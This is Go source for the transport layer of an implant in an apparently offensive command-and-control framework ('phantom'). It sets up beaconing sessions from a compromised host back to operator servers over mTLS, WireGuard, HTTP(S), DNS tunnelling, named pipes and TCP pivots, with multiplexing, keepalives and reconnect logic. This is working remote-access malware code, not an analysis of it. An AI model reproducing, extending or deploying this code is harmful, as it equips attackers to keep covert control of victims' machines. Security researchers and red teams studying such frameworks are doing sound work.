package transports


import (
	"net"


	"errors"
	"strconv"


	"log"

	"crypto/tls"

	"github.com/cryptdefender3232/phantom/implant/phantom/transports/mtls"


	"github.com/hashicorp/yamux"


	"github.com/cryptdefender3232/phantom/implant/phantom/transports/wireguard"
	"golang.zx2c4.com/wireguard/device"


	"github.com/cryptdefender3232/phantom/implant/phantom/transports/httpclient"

	"github.com/cryptdefender3232/phantom/implant/phantom/transports/dnsclient"

	"github.com/cryptdefender3232/phantom/implant/phantom/transports/pivotclients"
	"google.golang.org/protobuf/proto"


	"net/url"
	"sync"

	pb "github.com/cryptdefender3232/phantom/protobuf/phantompb"

	"io"
	"time"
)

var (
	_ time.Duration
	_ io.ReadCloser
)

type Start func() error
type Stop func() error

func StartConnectionLoop(abort <-chan struct{}, temporaryC2 ...string) <-chan *Connection {

	log.Printf("Starting interactive session connection loop ...")

	nextConnection := make(chan *Connection)
	innerAbort := make(chan struct{})
	c2Generator := C2Generator(innerAbort, temporaryC2...)

	go func() {
		var connection *Connection
		defer close(nextConnection)
		defer func() {
			innerAbort <- struct{}{}
		}()
		for uri := range c2Generator {
			var err error

			log.Printf("Next CC = %s", uri.String())

			switch uri.Scheme {

			case "mtls":
				connection, err = mtlsConnect(uri)
				if err != nil {
					log.Printf("[mtls] Connection failed %s", err)
					continue
				}
			case "wg":
				connection, err = wgConnect(uri)
				if err != nil {
					log.Printf("[wg] Connection failed %s", err)
					continue
				}
			case "https":
				fallthrough
			case "http":
				connection, err = httpConnect(uri)
				if err != nil {
					log.Printf("[%s] Connection failed %s", uri.Scheme, err)
					continue
				}

			case "dns":
				connection, err = dnsConnect(uri)
				if err != nil {
					log.Printf("[dns] Connection failed %s", err)
					continue
				}

			case "namedpipe":
				connection, err = namedPipeConnect(uri)
				if err != nil {
					log.Printf("[namedpipe] Connection failed %s", err)
					continue
				}

			case "tcppivot":
				connection, err = tcpPivotConnect(uri)
				if err != nil {
					log.Printf("[tcppivot] Connection failed %s", err)
					continue
				}

			default:
				log.Printf("Unknown c2 protocol %s", uri.Scheme)
			}

			select {
			case nextConnection <- connection:
			case <-abort:
				return
			}
		}
	}()
	return nextConnection
}

func mtlsConnect(uri *url.URL) (*Connection, error) {

	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{})
	done := make(chan struct{})
	var conn *tls.Conn
	var muxSession *yamux.Session

	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		once:    &sync.Once{},
		IsOpen:  false,
		uri:     uri,

		cleanup: func() {
			log.Printf("[mtls] lost connection, cleanup...")
			close(done)
			if muxSession != nil {
				muxSession.Close()
			}
			if conn != nil {
				conn.Close()
			}
			close(recv)
		},
	}

	connection.Stop = func() error {
		log.Printf("[mtls] Stop()")
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		log.Printf("Connecting -> %s", uri.Host)
		lport, err := strconv.Atoi(uri.Port())
		if err != nil {
			log.Printf("Error parsing mtls listen port %s (default to 8888)", err)
			lport = 8888
		}
		conn, err = mtls.MtlsConnect(uri.Hostname(), uint16(lport))
		if err != nil {
			return err
		}
		if conn == nil {
			errMsg := ""
			errMsg = "mtls connection returned nil conn"
			return errors.New(errMsg)
		}
		if _, err := conn.Write([]byte(mtls.YamuxPreface)); err != nil {
			conn.Close()
			return err
		}
		cfg := yamux.DefaultConfig()
		cfg.Logger = log.Default()
		cfg.LogOutput = nil
		cfg.Logger = nil
		cfg.LogOutput = io.Discard
		muxSession, err = yamux.Client(conn, cfg)
		if err != nil {
			conn.Close()
			return err
		}
		if muxSession == nil {
			conn.Close()
			errMsg := ""
			errMsg = "[mtls] failed to create yamux session (nil)"
			return errors.New(errMsg)
		}
		connection.IsOpen = true

		go func() {
			defer connection.Cleanup()
			sendSem := make(chan struct{}, 64)
			ticker := time.NewTicker(mtls.PingInterval)
			defer ticker.Stop()

			sendEnvelope := func(envelope *pb.Envelope) {
				if envelope == nil {
					return
				}
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func(envelope *pb.Envelope) {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					if isNilInterface(stream) {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := mtls.WriteEnvelope(stream, envelope); err != nil {
						connection.Cleanup()
						return
					}
				}(envelope)
			}

			sendPing := func() {
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func() {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					if isNilInterface(stream) {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := mtls.WritePing(stream); err != nil {
						connection.Cleanup()
						return
					}
				}()
			}

			for {
				select {
				case envelope, ok := <-send:
					if !ok {
						return
					}
					sendEnvelope(envelope)
				case <-ticker.C:
					sendPing()
				case <-done:
					return
				}
			}
		}()

		go func() {
			defer connection.Cleanup()
			streamSem := make(chan struct{}, 128)
			for {
				stream, err := muxSession.Accept()
				if err != nil {
					return
				}
				if isNilInterface(stream) {
					return
				}

				select {
				case streamSem <- struct{}{}:
				case <-done:
					stream.Close()
					return
				}

				go func() {
					defer func() {
						<-streamSem
					}()
					defer stream.Close()
					envelope, err := mtls.ReadEnvelope(stream)
					if err != nil {
						return
					}
					if envelope != nil {
						select {
						case recv <- envelope:
						case <-done:
						}
					}
				}()
			}
		}()

		return nil
	}

	return connection, nil
}


func wgConnect(uri *url.URL) (*Connection, error) {

	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{})
	done := make(chan struct{})

	var conn net.Conn
	var dev *device.Device
	var muxSession *yamux.Session
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		once:    &sync.Once{},
		uri:     uri,
		IsOpen:  false,
		cleanup: func() {
			log.Printf("[wg] lost connection, cleanup...")
			close(done)
			if muxSession != nil {
				muxSession.Close()
			}
			if conn != nil {
				conn.Close()
			}
			if dev != nil {
				dev.Down()
			}
			close(recv)
		},
	}

	connection.Stop = func() error {
		log.Printf("[wg] Stop()")
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		log.Printf("Connecting -> %s", uri.Host)
		lport, err := strconv.Atoi(uri.Port())
		if err != nil {
			log.Printf("Error parsing wg listen port %s (default to 53)", err)
			lport = 53
		}
		addrs, err := net.LookupHost(uri.Hostname())
		if err != nil {
			return err
		}
		if len(addrs) == 0 {
			return errors.New("{{if .Config.Debug}}Invalid address{{end}}")
		}
		hostname := addrs[0]
		conn, dev, err = wireguard.WGConnect(hostname, uint16(lport))
		if err != nil {
			return err
		}
		if _, err := conn.Write([]byte(wireguard.YamuxPreface)); err != nil {
			conn.Close()
			dev.Down()
			return err
		}
		cfg := yamux.DefaultConfig()
		cfg.Logger = log.Default()
		cfg.LogOutput = nil
		cfg.Logger = nil
		cfg.LogOutput = io.Discard
		muxSession, err = yamux.Client(conn, cfg)
		if err != nil {
			conn.Close()
			dev.Down()
			return err
		}
		connection.IsOpen = true

		go func() {
			defer connection.Cleanup()
			sendSem := make(chan struct{}, 64)
			ticker := time.NewTicker(wireguard.PingInterval)
			defer ticker.Stop()

			sendEnvelope := func(envelope *pb.Envelope) {
				if envelope == nil {
					return
				}
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func(envelope *pb.Envelope) {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := wireguard.WriteEnvelope(stream, envelope); err != nil {
						connection.Cleanup()
						return
					}
				}(envelope)
			}

			sendPing := func() {
				select {
				case sendSem <- struct{}{}:
				case <-done:
					return
				}
				go func() {
					defer func() {
						<-sendSem
					}()
					stream, err := muxSession.Open()
					if err != nil {
						connection.Cleanup()
						return
					}
					defer stream.Close()
					if err := wireguard.WritePing(stream); err != nil {
						connection.Cleanup()
						return
					}
				}()
			}

			for {
				select {
				case envelope, ok := <-send:
					if !ok {
						return
					}
					sendEnvelope(envelope)
				case <-ticker.C:
					sendPing()
				case <-done:
					return
				}
			}
		}()

		go func() {
			defer connection.Cleanup()
			streamSem := make(chan struct{}, 128)
			for {
				stream, err := muxSession.Accept()
				if err != nil {
					return
				}

				select {
				case streamSem <- struct{}{}:
				case <-done:
					stream.Close()
					return
				}

				go func() {
					defer func() {
						<-streamSem
					}()
					defer stream.Close()
					envelope, err := wireguard.ReadEnvelope(stream)
					if err != nil {
						return
					}
					if envelope != nil {
						select {
						case recv <- envelope:
						case <-done:
						}
					}
				}()
			}
		}()

		return nil
	}

	return connection, nil
}


func httpConnect(uri *url.URL) (*Connection, error) {
	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{}, 1)
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		once:    &sync.Once{},
		uri:     uri,
		IsOpen:  false,
		cleanup: func() {
			log.Printf("[http] lost connection, cleanup...")
			ctrl <- struct{}{}
			close(recv)
		},
	}

	connection.Stop = func() error {
		log.Printf("[http] Stop()")
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		log.Printf("Connecting -> http(s)://%s", uri.Host)
		opts := httpclient.ParseHTTPOptions(uri)
		client, err := httpclient.HTTPStartSession(uri.Host, uri.Path, opts)
		if err != nil {
			log.Printf("http(s) connection error %v", err)
			return err
		}
		connection.IsOpen = true
		connection.proxyURL, _ = url.Parse(client.ProxyURL)

		go func() {
			defer connection.Cleanup()
			for envelope := range send {
				log.Printf("[http] send envelope ...")
				go client.WriteEnvelope(envelope)
			}
		}()

		go func() {
			defer connection.Cleanup()
			errCount := 0
			for {
				select {
				case <-ctrl:
					return
				default:
					envelope, err := client.ReadEnvelope()
					if err == io.EOF {
						log.Printf("[http] eof")
						return
					}
					switch errType := err.(type) {
					case nil:
						errCount = 0
						if envelope != nil {
							recv <- envelope
						}
					case *url.Error:
						errCount++
						if err, ok := errType.Err.(net.Error); ok && err.Timeout() {
							log.Printf("timeout error #%d", errCount)
							if errCount < opts.MaxErrors {
								continue
							}
						}
						return
					case net.Error:
						errCount++
						if errType.Timeout() {
							log.Printf("timeout error #%d", errCount)
							if errCount < opts.MaxErrors {
								continue
							}
						}
						return
					default:
						errCount++
						log.Printf("[http] error: %#v", err)
						if errCount < opts.MaxErrors {
							continue
						}
						return
					}
				}
			}
		}()

		return nil
	}

	return connection, nil
}


func dnsConnect(uri *url.URL) (*Connection, error) {
	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{}, 1)
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		once:    &sync.Once{},
		IsOpen:  true,
		cleanup: func() {
			log.Printf("[dns] lost connection, cleanup...")
			ctrl <- struct{}{}
			close(recv)
		},
	}

	connection.Stop = func() error {
		log.Printf("[dns] Stop()")
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		dnsParent := uri.Hostname()
		log.Printf("Attempting to connect via DNS via parent: %s\n", dnsParent)
		opts := dnsclient.ParseDNSOptions(uri)
		client, err := dnsclient.DNSStartSession(dnsParent, opts)
		if err != nil {
			return err
		}
		log.Printf("Starting new session with id = %v\n", client)

		go func() {
			defer connection.Cleanup()
			for envelope := range send {
				client.WriteEnvelope(envelope)
			}
		}()

		go func() {
			errCount := 0
			defer connection.Cleanup()
			for {
				select {
				case <-ctrl:
					return
				default:
					envelope, err := client.ReadEnvelope()
					switch err {
					case nil:
						errCount = 0
						if envelope != nil {
							recv <- envelope
						}
						time.Sleep(time.Millisecond * 250)
					case dnsclient.ErrTimeout:
						errCount++
						log.Printf("[dns] timeout")
						if errCount < opts.MaxErrors {
							continue
						}
					case dnsclient.ErrClosed:
						log.Printf("[dns] session is closed")
						return
					case io.EOF:
						log.Printf("[dns] eof")
						return
					default:
						errCount++
						log.Printf("[dns] error: %s", err)
						if errCount < opts.MaxErrors {
							continue
						}
						return
					}
				}
			}
		}()

		return nil
	}

	return connection, nil
}


func tcpPivotConnect(uri *url.URL) (*Connection, error) {

	send := make(chan *pb.Envelope)
	recv := make(chan *pb.Envelope)
	ctrl := make(chan struct{}, 1)
	pingCtrl := make(chan struct{}, 1)
	connection := &Connection{
		Send:    send,
		Recv:    recv,
		ctrl:    ctrl,
		tunnels: map[uint64]*Tunnel{},
		mutex:   &sync.RWMutex{},
		once:    &sync.Once{},
		IsOpen:  true,
		cleanup: func() {
			log.Printf("[tcp pivot] lost connection, cleanup...")
			pingCtrl <- struct{}{}
			ctrl <- struct{}{}
			close(recv)
		},
	}

	connection.Stop = func() error {
		log.Printf("[tcp pivot] Stop()")
		connection.Cleanup()
		return nil
	}

	connection.Start = func() error {
		log.Printf("Attempting to connect via TCP Pivot to %s:%s\n",
			uri.Hostname(), uri.Port(),
		)

		opts := pivotclients.ParseTCPPivotOptions(uri)
		pivot, err := pivotclients.TCPPivotStartSession(uri.Host, opts)
		if err != nil {
			return err
		}

		go func() {
			for {
				select {
				case <-pingCtrl:
					return
				case <-time.After(time.Minute):
					log.Printf("[tcp pivot] peer ping...")
					data, _ := proto.Marshal(&pb.PivotPing{
						Nonce: uint32(time.Now().UnixNano()),
					})
					connection.Send <- &pb.Envelope{
						Type: pb.MsgPivotPeerPing,
						Data: data,
					}
					log.Printf("[tcp pivot] server ping...")
					data, _ = proto.Marshal(&pb.PivotPing{
						Nonce: uint32(time.Now().UnixNano()),
					})
					connection.Send <- &pb.Envelope{
						Type: pb.MsgPivotServerPing,
						Data: data,
					}
				}
			}
		}()

		go func() {
			defer func() {
				connection.Cleanup()
			}()
			for envelope := range send {
				log.Printf("[tcp pivot] send loop envelope type %d\n", envelope.Type)
				pivot.WriteEnvelope(envelope)
			}
		}()

		go func() {
			defer connection.Cleanup()
			for {
				envelope, err := pivot.ReadEnvelope()
				if err == io.EOF {
					log.Printf("[tcp pivot] eof")
					return
				}
				if err != nil {
					log.Printf("[tcp pivot] read envelope error: %s", err)
					continue
				}
				if envelope == nil {
					log.Printf("[tcp pivot] read nil envelope")
					continue
				}
				if envelope.Type == pb.MsgPivotPeerPing {
					log.Printf("[tcp pivot] received peer pong")
					continue
				}
				if err == nil {
					recv <- envelope
					log.Printf("[tcp pivot] Receive loop envelope type %d\n", envelope.Type)
				}
			}
		}()

		return nil
	}

	return connection, nil
}

